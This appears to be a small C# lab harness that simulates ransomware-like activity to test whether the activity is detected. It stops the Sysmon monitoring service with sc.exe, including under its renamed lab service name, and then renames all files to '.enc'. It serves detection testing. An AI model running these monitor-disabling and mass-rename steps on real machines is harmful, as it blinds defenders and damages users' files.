// Tries to blind the sandbox: stops Sysmon, then renames the files while (it hopes) nobody watches.
// Windows file auditing still sees the renames, and the attempt itself is the main finding.
static class Program
{
    static void Main()
    {
        Lab.Check();
        Lab.Run("sc.exe", "stop Sysmon64");
        Lab.Run("sc.exe", "stop SvcHelper64");  // the name it has in the lab VM
        Lab.RenameAll(".enc");
    }
}
